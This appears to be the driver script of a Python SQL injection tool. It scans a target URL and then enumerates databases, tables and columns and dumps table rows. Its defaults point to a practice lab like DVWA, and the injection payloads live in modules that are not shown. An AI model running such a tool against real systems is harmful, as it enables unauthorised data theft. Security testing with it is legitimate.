#!/usr/bin/env python3
"""SQL Injection Testing & Exploitation Tool.

Usage:
    python sqli_tool.py
    python sqli_tool.py --url "http://target/page.php?id=1"
    python sqli_tool.py --cookie "PHPSESSID=xxx; security=low"
"""

import argparse
import sys
from urllib.parse import unquote

from sqli_tool.config import DEFAULT_URL, DEFAULT_COOKIES
from sqli_tool.scanner import Scanner
from sqli_tool.exploiter import Exploiter

# System databases to skip when enumerating
_SYSTEM_DBS = {
    "information_schema", "mysql", "performance_schema", "sys",
    "pg_catalog", "postgres", "template0", "template1",
    "master", "model", "msdb", "tempdb",
    "sqlite_master", "sqlite_sequence", "sqlite_temp_master",
}


def parse_cookies(raw: str) -> dict[str, str]:
    cookies: dict[str, str] = {}
    for part in raw.split(";"):
        part = part.strip()
        if "=" in part:
            key, value = part.split("=", 1)
            cookies[key.strip()] = value.strip()
    return cookies


def format_cookie_string(cookies: dict[str, str]) -> str:
    return "; ".join(f"{k}={v}" for k, v in cookies.items())


def print_separator(char: str = "-", width: int = 60) -> None:
    print(char * width)


def is_system_db(db_name: str) -> bool:
    """Check if a database name is a known system database."""
    return db_name.lower() in _SYSTEM_DBS


def main() -> None:
    parser = argparse.ArgumentParser(
        description="SQL Injection Testing & Exploitation Tool",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python sqli_tool.py
  python sqli_tool.py --url "http://192.168.1.10/vuln.php?id=1"
  python sqli_tool.py -c "PHPSESSID=abc123; security=low"
        """,
    )
    parser.add_argument(
        "-u", "--url",
        default=DEFAULT_URL,
        help="Target URL with query parameters",
    )
    parser.add_argument(
        "-c", "--cookie",
        default=format_cookie_string(DEFAULT_COOKIES),
        help="Cookie string",
    )
    parser.add_argument(
        "--limit",
        type=int,
        default=50,
        help="Max rows to dump per table (default: 50)",
    )
    parser.add_argument(
        "--skip-system",
        action="store_true",
        default=True,
        help="Skip system databases (default: on)",
    )
    parser.add_argument(
        "--all-dbs",
        action="store_true",
        help="Include system databases in enumeration",
    )
    parser.add_argument(
        "-d", "--db",
        default=None,
        help="Only enumerate the specified database (e.g. -d dvwa)",
    )
    args = parser.parse_args()

    url = args.url
    cookies = parse_cookies(args.cookie)
    row_limit = args.limit
    include_system = args.all_dbs
    target_db_filter: str | None = args.db

    print("=" * 60)
    print("  SQL Injection Testing Tool")
    print("=" * 60)
    print(f"\n[*] Target URL : {unquote(url)}")
    print(f"[*] Cookies    : {cookies}")
    print()

    # ---- Phase 1: Scan ----
    print("[Phase 1] Scanning for SQL injection vulnerabilities...\n")
    scanner = Scanner(url, cookies)
    result = scanner.scan()

    if not result.vulnerable:
        print("[-] No SQL injection vulnerability detected.")
        if result.details:
            print(f"\nDetails:\n{result.details}")
        sys.exit(0)

    print(f"[+] VULNERABILITY FOUND!")
    print(f"    Parameter : {result.vuln_param}")
    print(f"    Method    : {result.method}")
    print(f"    DB Type   : {result.db_type or 'unknown'}")
    print(f"    Payload   : {result.payload}")
    print()

    # ---- Phase 2: Exploit ----
    print("[Phase 2] Exploiting vulnerability...")
    print()
    exploiter = Exploiter(result, url, cookies)

    # -- Enumerate databases --
    print("[*] Enumerating databases...")
    databases = exploiter.get_databases()
    if not databases:
        print("    (no databases found or extraction not supported)")
        print()
        print("=" * 60)
        print("  Done — no databases extracted.")
        print("=" * 60)
        sys.exit(0)

    for db in databases:
        marker = " (SKIPPED - system)" if (is_system_db(db) and include_system is False) else ""
        print(f"    - {db}{marker}")

    # Filter databases
    if target_db_filter:
        target_dbs = [db for db in databases if db == target_db_filter]
        if not target_dbs:
            print(f"\n[!] Database '{target_db_filter}' not found.")
            print(f"    Available: {', '.join(databases)}")
            sys.exit(0)
    elif not include_system:
        target_dbs = [db for db in databases if not is_system_db(db)]
        if not target_dbs:
            print("\n[!] All databases are system databases. Use --all-dbs to include them.")
            sys.exit(0)
    else:
        target_dbs = databases

    print(f"\n[*] Will enumerate {len(target_dbs)} database(s)\n")

    # -- Enumerate each database --
    for db_idx, database in enumerate(target_dbs):
        print_separator("=")
        print(f"  Database [{db_idx + 1}/{len(target_dbs)}]: {database}")
        print_separator("=")

        # --- Tables ---
        print(f"\n[*] Enumerating tables in '{database}'...")
        tables = exploiter.get_tables(database)
        if not tables:
            print("    (no tables found)")
            continue

        for i, t in enumerate(tables):
            print(f"    [{i + 1}] {t}")
        print(f"\n    Total: {len(tables)} table(s)")

        # --- For each table: columns + data ---
        for tbl_idx, table in enumerate(tables):
            print()
            print_separator()
            print(f"  Table [{tbl_idx + 1}/{len(tables)}]: {database}.{table}")
            print_separator()

            # -- Columns --
            columns = exploiter.get_columns(table, database)
            if not columns:
                print("    (no columns found — skipping)")
                continue

            print(f"\n    Columns ({len(columns)}):")
            print(f"    {', '.join(columns)}")

            # -- Row count --
            row_count = exploiter.get_row_count(table, database)
            if row_count > 0:
                print(f"\n    Row count: {row_count}")

            # -- Data --
            print(f"\n    [*] Dumping data (limit: {row_limit})...")
            rows = exploiter.dump_table(table, columns, database, limit=row_limit)

            if not rows:
                print("    (no data returned)")
                continue

            # Print as a formatted table
            col_widths = [len(c) for c in columns]
            for row in rows:
                for i, cell in enumerate(row):
                    col_widths[i] = max(col_widths[i], min(len(str(cell)), 60))

            # Header
            header_parts = [columns[i].ljust(col_widths[i]) for i in range(len(columns))]
            print(f"\n    | {' | '.join(header_parts)} |")
            print(f"    |-{'-|-'.join('-' * w for w in col_widths)}-|")

            # Rows
            for row in rows:
                cells = []
                for i in range(len(columns)):
                    val = str(row[i]) if i < len(row) else ""
                    if len(val) > 60:
                        val = val[:57] + "..."
                    cells.append(val.ljust(col_widths[i]))
                print(f"    | {' | '.join(cells)} |")

            print(f"\n    {len(rows)} row(s) dumped.")

    print()
    print("=" * 60)
    print("  Done — exploitation complete.")
    print("=" * 60)


if __name__ == "__main__":
    main()
